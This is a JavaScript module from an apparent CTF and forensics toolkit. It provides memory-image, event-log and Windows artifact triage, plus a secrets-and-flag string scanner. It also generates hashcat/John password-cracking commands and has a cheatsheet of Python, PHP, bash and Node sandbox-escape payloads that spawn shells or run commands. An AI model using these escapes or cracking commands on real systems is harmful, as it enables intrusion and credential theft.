/*
 * guide.js — 指导类操作：内存镜像、Windows 取证、口令破解命令生成、字典生成、沙箱速查、路线图。
 * 这些操作要么需要本机重型工具（Volatility/mimikatz/evtx），要么是纯知识检索：
 * 本模块把它们固化成「命令 + 判据」的可复制文本，避免每次现场回忆。
 */
import { strBytes, bytesStr, hexOf, fmtSize, crc32Hex } from "./util.js";
import { register } from "./registry.js";

/* ---------------- 内存镜像 ---------------- */
register({
  id: "mem-image-identify",
  cat: "memory",
  name: "内存镜像格式识别",
  desc: "按头部判定 raw/lime/crash dump/hiberfil/vmem/hyper-v，给出对应 Volatility3 参数与常用插件序列。",
  tags: ["hot", "forensic"],
  kind: "file",
  runFile: async (bytes, p, ctx) => {
    const h = hexOf(bytes.subarray(0, 16));
    let fmt = "raw（无头，纯物理内存）";
    if (h.startsWith("454d694c")) fmt = "LiME（EMiL 头，含内存段表）";
    else if (h.startsWith("5041474544554d50")) fmt = "Windows crash dump (PAGEDUMP)";
    else if (h.startsWith("5041474544553634")) fmt = "Windows crash dump 64 (PAGEDU64)";
    else if (h.startsWith("4d444d5093a7")) fmt = "Windows 全内存 dump (DMP)";
    else if (h.startsWith("72667374")) fmt = "Hyper-V saved state?";
    else if (bytesStr(bytes.subarray(0, 8)) === "HIBR") fmt = "hiberfil.sys（休眠文件，内含内存镜像）";
    else if (bytesStr(bytes.subarray(0, 4)) === "VMEM") fmt = "VMware .vmem";
    else if (h.startsWith("4c694d45")) fmt = "LiME";
    const rows = [
      `文件 ${ctx.name || ""}  ${fmtSize(bytes.length)}`,
      `头 16 字节 ${h}`,
      `判定格式：${fmt}`,
      "",
      "Volatility 3 用法：",
      "  vol -f mem.raw windows.info",
      "  vol -f mem.raw windows.pslist | windows.pstree",
      "  vol -f mem.raw windows.cmdline",
      "  vol -f mem.raw windows.netscan",
      "  vol -f mem.raw windows.filescan | Select-String flag",
      "  vol -f mem.raw windows.dumpfiles --virtaddr <addr>",
      "  vol -f mem.raw windows.malfind",
      "安装：pip install volatility3（需 symbols 自动下载，或 --symbol-dirs 指向本地 symbols）",
      "",
      "Volatility 2（老镜像常用 profile）：",
      "  vol.py -f mem.raw imageinfo",
      "  vol.py -f mem.raw --profile=Win7SP1x64 pslist / cmdscan / consoles / hashdump",
      "",
      "高频考点：",
      "· 记事本/命令行残留 → cmdscan、consoles、clipboard",
      "· 浏览器历史 → chromehistory / firefoxhistory",
      "· 密码哈希 → hashdump（再 hashcat -m 1000）",
      "· 截图 → windows.sessions + 找 .png 内存残片（gimp 打开 raw，按宽高试）",
    ];
    return { text: rows.join("\n") };
  },
});

register({
  id: "mem-strings-triage",
  cat: "memory",
  name: "镜像字符串快筛",
  desc: "大镜像先抽 flag/口令/URL/邮箱/注册表键等高价值串，避免上来就跑完整插件（很慢）。",
  kind: "file",
  params: [
    { key: "kw", label: "正则", type: "text", default: "flag\\{|ctf\\{|password|passwd|pwd=|token|@[a-z0-9.-]+\\.[a-z]{2,}" },
    { key: "min", label: "最短长度", type: "number", default: 6 },
    { key: "limit", label: "最大扫描 MB", type: "number", default: 512 },
  ],
  runFile: async (bytes, p) => {
    const limit = Math.min(bytes.length, (Number(p.limit) || 512) * 1048576);
    const slice = bytes.subarray(0, limit);
    const re = (() => { try { return new RegExp(p.kw, "i"); } catch { return null; } })();
    const min = Number(p.min) || 6;
    /* 高价值模式不参与配额：镜像里 DLL 导出名几千条，早先「攒够 5000 条就停」会把
     * 尾部几百 MB 的私钥/flag 全漏掉。这里对它们单独留档，且永不中断扫描。 */
    const HIGH = /flag\{|ctf\{|---[- ]?BEGIN [A-Z ]{0,20}PRIVATE KEY|ssh-(?:rsa|dss|ed25519)|PuTTY-User-Key-File/i;
    const CAP = Number(p.max) || 4000;
    const hi = [], out = [];
    const seen = new Set();
    let cur = "";
    const push = (s) => {
      if (s.length < min) return;
      if (HIGH.test(s)) { if (hi.length < 200 && !hi.includes(s)) hi.push(s); return; }
      if (!re || re.test(s)) {
        if (out.length < CAP && !seen.has(s)) { seen.add(s); out.push(s); }
      }
    };
    for (let i = 0; i < slice.length; i++) {
      const b = slice[i];
      if (b >= 32 && b < 127) {
        cur += String.fromCharCode(b);
        if (cur.length >= 512) { push(cur); cur = ""; }   // 超长可打印区截断，防止一条串吃满内存
      } else { push(cur); cur = ""; }
    }
    push(cur);
    const lines = [];
    if (hi.length) lines.push(`【高价值命中 ${hi.length} 条】`, ...hi.map((s) => "  " + s), "");
    lines.push(`【其它命中 ${out.length} 条（按出现顺序，上限 ${CAP}）】`, ...out.slice(0, 300));
    return { text: `扫描 ${fmtSize(slice.length)}，高价值 ${hi.length} 条 / 其它 ${out.length} 条\n\n` + lines.join("\n") };
  },
});

/* ---------------- Windows 取证 ---------------- */
register({
  id: "evtx-strings",
  cat: "winforensic",
  name: "EVTX 事件日志快读",
  desc: "EVTX 是二进制 XML：这里抽 UTF-16/UTF-8 串并按登录、进程创建、PowerShell 等关键字分组，快速定位关键事件。",
  tags: ["forensic"],
  kind: "file",
  runFile: async (bytes, p, ctx) => {
    const head = hexOf(bytes.subarray(0, 8));
    if (!head.startsWith("456c6646696c65")) throw new Error("不是 EVTX（应含 ElfFile 头）");
    const u16 = [];
    let cur = "";
    for (let i = 0; i + 1 < bytes.length; i += 2) {
      const lo = bytes[i], hi = bytes[i + 1];
      if (hi === 0 && lo >= 32 && lo < 127) cur += String.fromCharCode(lo);
      else { if (cur.length >= 4) u16.push(cur); cur = ""; }
    }
    const asc = bytesStr(bytes).match(/[\x20-\x7e]{6,}/g) || [];
    const all = [...new Set([...u16, ...asc])];
    const groups = {
      "登录/账户": /logon|4624|4625|4672|4720|账户|Administrator/i,
      "进程/命令": /cmd\.exe|powershell|whoami|net user|\.exe|Process Create|4688/i,
      "服务/持久化": /sc create|schtasks|Run\\|Service|7045/i,
      "网络": /http|ftp|\d+\.\d+\.\d+\.\d+:\d+/i,
      "flag/敏感": /flag|pass|secret|token/i,
    };
    const out = [];
    for (const [name, re] of Object.entries(groups)) {
      const hits = all.filter((s) => re.test(s)).slice(0, 15);
      if (hits.length) out.push(`【${name}】\n  ` + hits.join("\n  "));
    }
    return { text: `EVTX ${fmtSize(bytes.length)}，可读串 ${all.length}\n\n` + (out.join("\n\n") || "未命中关键字，可用「镜像字符串快筛」自定义正则") };
  },
});

register({
  id: "win-artifacts",
  cat: "winforensic",
  name: "Windows 痕迹清单",
  desc: "按题目问的东西给出精确路径与解析命令（注册表、浏览器、USB、最近文件、回收站、计划任务）。",
  kind: "guide",
  params: [{ key: "topic", label: "关注点", type: "select", default: "all", options: [
    { value: "all", label: "全部" }, { value: "usb", label: "USB 设备" }, { value: "browser", label: "浏览器历史" },
    { value: "reg", label: "注册表" }, { value: "file", label: "最近文件/回收站" }, { value: "task", label: "计划任务/服务" },
  ] }],
  run: (t, p) => {
    const blocks = {
      usb: ["【USB 设备】",
        "  SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\EMDMgmt",
        "  SYSTEM\\CurrentControlSet\\Enum\\USBSTOR\\Disk&Ven_*/<序列号>  → 首次接入时间",
        "  SYSTEM\\...\\Control\\DeviceClasses\\{53f56307-...} → 最后接入时间",
        "  解析：Registry Explorer / regripper -p usb"],
      browser: ["【浏览器历史】",
        "  Chrome/Edge: %LOCALAPPDATA%\\...\\User Data\\Default\\History (SQLite)",
        "    SELECT url,title,last_visit_time FROM urls ORDER BY last_visit_time DESC;",
        "    Chrome 时间 = 1601-01-01 起的微秒；本工具「时间戳转换」可换。",
        "  Firefox: places.sqlite → moz_places / moz_historyvisits",
        "  下载记录：History 表 downloads"],
      reg: ["【注册表关键键】",
        "  Run/RunOnce 自启、Winlogon Shell、IFEO 劫持、Services 映像路径",
        "  USB 历史、ShimCache（AppCompatCache）、AmCache、UserAssist",
        "  工具：regripper -r NTUSER.DAT -f all；Registry Explorer"],
      file: ["【最近文件 / 回收站】",
        "  %APPDATA%\\Microsoft\\Windows\\Recent\\*.lnk（解析目标路径与时间）",
        "  C:\\$Recycle.Bin\\<SID>\\$I*（原始路径）",
        "  JumpLists: AutomaticDestinations-ms（ole）",
        "  MFT：$MFT 用 MFTECmd 解析，看创建/修改/访问时间"],
      task: ["【计划任务 / 服务】",
        "  C:\\Windows\\System32\\Tasks\\*（XML，含命令行与触发器）",
        "  SYSTEM\\...\\Services\\<name>\\ImagePath",
        "  日志：7045（服务安装）、4698（计划任务创建）"],
    };
    const keys = p.topic === "all" ? Object.keys(blocks) : [p.topic];
    return keys.map((k) => (blocks[k] || []).join("\n")).join("\n\n") +
      "\n\n通用套路：先拿「时间线锚点」（题目给的案发时间），再围绕锚点 ±10 分钟看日志、文件、浏览器、USB。";
  },
});

/* ---------------- 口令 / 字典 ---------------- */
register({
  id: "hashcat-gen",
  cat: "crack",
  name: "hashcat / John 命令生成",
  desc: "按哈希类型或文件类型生成完整破解命令（含模式号、字典、规则、掩码），避免记错 -m。",
  kind: "guide",
  params: [
    { key: "type", label: "目标", type: "select", default: "md5", options: [
      { value: "md5", label: "MD5" }, { value: "sha1", label: "SHA-1" }, { value: "sha256", label: "SHA-256" },
      { value: "ntlm", label: "NTLM" }, { value: "bcrypt", label: "bcrypt" }, { value: "zip", label: "ZIP (ZipCrypto)" },
      { value: "zipaes", label: "ZIP (AES)" }, { value: "rar", label: "RAR" }, { value: "7z", label: "7z" },
      { value: "pdf", label: "PDF" }, { value: "office", label: "Office" }, { value: "wifi", label: "WPA/WPA2" },
    ] },
    { key: "hash", label: "哈希（可留空）", type: "text", default: "<hash>" },
  ],
  run: (t, p) => {
    const h = String(p.hash || "<hash>").trim() || "<hash>";
    const M = {
      md5: ["0", `hashcat -m 0 ${h} rockyou.txt`, "john --format=raw-md5 hash.txt"],
      sha1: ["100", `hashcat -m 100 ${h} rockyou.txt`, "john --format=raw-sha1 hash.txt"],
      sha256: ["1400", `hashcat -m 1400 ${h} rockyou.txt`, "john --format=raw-sha256 hash.txt"],
      ntlm: ["1000", `hashcat -m 1000 ${h} rockyou.txt`, "john --format=nt hash.txt"],
      bcrypt: ["3200", `hashcat -m 3200 ${h} rockyou.txt`, "john --format=bcrypt hash.txt"],
      zip: ["17200", `zip2john x.zip > z.hash && hashcat -m 17200 z.hash rockyou.txt`, "john --format=pkzip z.hash"],
      zipaes: ["13600", `zip2john x.zip > z.hash && hashcat -m 13600 z.hash rockyou.txt`, "（本工具「ZIP 字典爆破」只支持 ZipCrypto）"],
      rar: ["13000", `rar2john x.rar > r.hash && hashcat -m 13000 r.hash rockyou.txt`, "RAR3 用 -m 12500"],
      "7z": ["11600", `7z2hashcat x.7z > s.hash && hashcat -m 11600 s.hash rockyou.txt`, ""],
      pdf: ["10500", `pdf2john x.pdf > p.hash && hashcat -m 10500 p.hash rockyou.txt`, ""],
      office: ["9600", `office2john x.docx > o.hash && hashcat -m 9600 o.hash rockyou.txt`, "老 .doc 用 -m 9700"],
      wifi: ["22000", `hcxdumptool / aircrack-ng 抓包 → hcxpcapngtool -o w.hash cap.pcapng && hashcat -m 22000 w.hash rockyou.txt`, ""],
    };
    const [mode, cmd, alt] = M[p.type] || M.md5;
    return [
      `目标 ${p.type}（hashcat -m ${mode}）`,
      "",
      "① 字典：",
      `  ${cmd}`,
      alt ? "  " + alt : "",
      "",
      "② 加规则（提升命中率，代价 ×N）：",
      `  hashcat -m ${mode} ${h} rockyou.txt -r rules/best64.rule`,
      "",
      "③ 掩码（已知长度/字符集，比字典快）：",
      `  hashcat -m ${mode} ${h} -a 3 ?l?l?l?l?d?d`,
      `  hashcat -m ${mode} ${h} -a 3 -i --increment-min 4 --increment-max 8 ?a?a?a?a?a?a?a?a`,
      "",
      "④ 常用掩码字符集：?l 小写 ?u 大写 ?d 数字 ?s 符号 ?a 全部 ?b 0x00-0xff",
      "",
      "⑤ 看进度/恢复：hashcat --status --status-timer=5；potfile 在 ~/.hashcat/hashcat.potfile",
    ].join("\n");
  },
});

register({
  id: "wordlist-gen",
  cat: "crack",
  name: "字典生成器",
  desc: "按前缀/字符集/长度/数字范围生成字典文件，支持前后缀与大小写变体（小规模爆破够用）。",
  params: [
    { key: "charset", label: "字符集", type: "text", default: "0123456789" },
    { key: "min", label: "最短长度", type: "number", default: 1 },
    { key: "max", label: "最长长度", type: "number", default: 4 },
    { key: "prefix", label: "固定前缀", type: "text", default: "" },
    { key: "suffix", label: "固定后缀", type: "text", default: "" },
    { key: "limit", label: "上限条数", type: "number", default: 100000 },
  ],
  run(t, p) {
    const cs = [...(p.charset || "0123456789")];
    const min = Math.max(1, Number(p.min) || 1), max = Math.max(min, Number(p.max) || 4);
    const limit = Number(p.limit) || 100000;
    const out = [];
    const rec = (s) => {
      if (out.length >= limit) return;
      if (s.length >= min) out.push(p.prefix + s + p.suffix);
      if (s.length >= max) return;
      for (const c of cs) { rec(s + c); if (out.length >= limit) return; }
    };
    rec("");
    return { text: `生成 ${out.length} 条（${cs.length} 字符集，长度 ${min}–${max}）\n\n` + out.slice(0, 300).join("\n") + (out.length > 300 ? `\n… 其余 ${out.length - 300} 条见下载文件` : ""),
      files: [{ name: "wordlist.txt", mime: "text/plain", bytes: strBytes(out.join("\n")) }] };
  },
});

/* ---------------- 沙箱 / 脚本 ---------------- */
register({
  id: "jail-cheatsheet",
  cat: "sandbox",
  name: "沙箱 / 限制绕过速查",
  desc: "Python jail、PHP  disabled_functions、bash 受限 shell 的常用绕过片段（按环境给可用 payload）。",
  kind: "guide",
  params: [{ key: "env", label: "环境", type: "select", default: "py", options: [
    { value: "py", label: "Python jail" }, { value: "php", label: "PHP" }, { value: "bash", label: "Bash" },
    { value: "js", label: "Node/JS" },
  ] }],
  run: (t, p) => {
    const py = [
      "【读文件】", "  print(open('/flag').read())", "  __import__('os').system('cat /flag')",
      "  print(().__class__.__bases__[0].__subclasses__())  # 找 os._wrap_close 等",
      "  [x for x in ().__class__.__base__.__subclasses__() if x.__name__=='catch_warnings'][0]()._module.__builtins__['__import__']('os').system('sh')",
      "【被禁 builtins 时】", "  ().__class__.__bases__[0].__subclasses__()",
      "  getattr(getattr(getattr(1,'__class__'),'__mro__')[1],'__subclasses__')()",
      "【字符串被过滤】", "  chr(95)+chr(95) 构造双下划线；八进制/十六进制转义",
      "【无回显】", "  os.system('cat /flag > /tmp/x')；或盲注按位 or sleep",
      "【常见过滤】", "  禁 eval/exec → 用 compile/exec of bytes；禁 import → __import__",
    ];
    const php = [
      "【命令执行】", "  system('cat /flag');", "  `cat /flag`;", "  passthru / shell_exec / popen / proc_open / pcntl_exec",
      "【绕禁用函数】", "  $a='sys'.'tem'; $a('cat /flag');",
      "  array_map('system',['cat /flag']);", "  call_user_func('system','cat /flag');",
      "  preg_replace('/.*/e','system(\"cat /flag\")','');  # PHP<7",
      "【无字母 payload】", "  异或 / 自增 / 取反 ~ 构造字符串：('~'^'...')",
      "【读文件】", "  highlight_file('/flag'); file_get_contents('/flag'); show_source();",
      "【绕 open_basedir】", "  glob('/*'); scandir('/'); SplFileObject；chdir+ini_set",
    ];
    const bash = [
      "【受限 shell 逃逸】", "  bash -i", "  python -c 'import pty;pty.spawn(\"/bin/sh\")'",
      "  vi → :!/bin/sh     less → !/bin/sh", "  echo os.system('/bin/sh') > x.py; python x.py",
      "【绕字符过滤】", "  cat /fl''ag   cat /fl\\ag   /bin/c?t /flag   $(printf '\\x63\\x61\\x74') /flag",
      "  ${IFS} 代替空格；$@ ；<> 重定向",
      "【无空格】", "  cat</flag   {cat,/flag}",
    ];
    const js = [
      "【读文件】", "  require('fs').readFileSync('/flag')", "  process.binding('fs')…",
      "【绕过滤】", "  global['pro'+'cess'].mainModule.require('child_process').execSync('cat /flag')",
      "  this.constructor.constructor('return process')().mainModule.require('fs')",
      "【无 require】", "  process.mainModule.require('child_process')",
    ];
    const map = { py, php, bash, js };
    return (map[p.env] || py).join("\n") + "\n\n提示：先用「文本体检」判断题目给的是哪种环境（报错信息/函数名），再套用对应片段。";
  },
});

/* ---------------- 路线图 ---------------- */
register({
  id: "misc-roadmap",
  cat: "kb",
  name: "杂项通用解题流程",
  desc: "拿到文件后的标准处置顺序：识别 → 剥离 → 隐写 → 编码 → 取证，附每步该用的操作与判据。",
  kind: "guide",
  run: () => [
    "① 先看清是什么（30 秒）",
    "  「文件类型识别」→ 真类型、大小、尾部附加数据、建议操作",
    "  「strings」/「十六进制查看」→ 头部与肉眼可见线索",
    "",
    "② 剥离（最容易被忽略）",
    "  「内嵌文件雕刻」→ 抠出 PNG/ZIP/PDF；「ZIP 结构 / 伪加密」→ 改标志位直接解",
    "  「PNG 块解析」「JPEG 结构与 EXIF」→ 尾部数据与文本块",
    "",
    "③ 按类型进隐写",
    "  图片：LSB → 位平面 → 色道运算 → 双图差异 → steghide",
    "  动图：GIF 帧提取 / APNG 帧提取（找只在一帧出现的字）",
    "  音频：频谱图 → 音频 LSB → MP3 尾部 → steghide",
    "  文档：Office 拆包 / PDF 流；流量：HTTP 对象 → TCP 流 → USB 键盘",
    "",
    "④ 拿到可疑串再解编码",
    "  「一把梭」自动试 base64/32/16/url/uu/xx/hex/摩斯/栅栏…；",
    "  手上有线索（如「这是 base100」）→ 直接进对应操作页",
    "",
    "⑤ 出不来就换维度",
    "  看时间线（日志/时间戳）、看密钥（题目名/描述/附件名/EXIF 作者）、",
    "  看是否套娃（zip 里 zip、图里图）、看是否需要外部重型工具（按「本地工具索引」找）。",
  ].join("\n"),
});
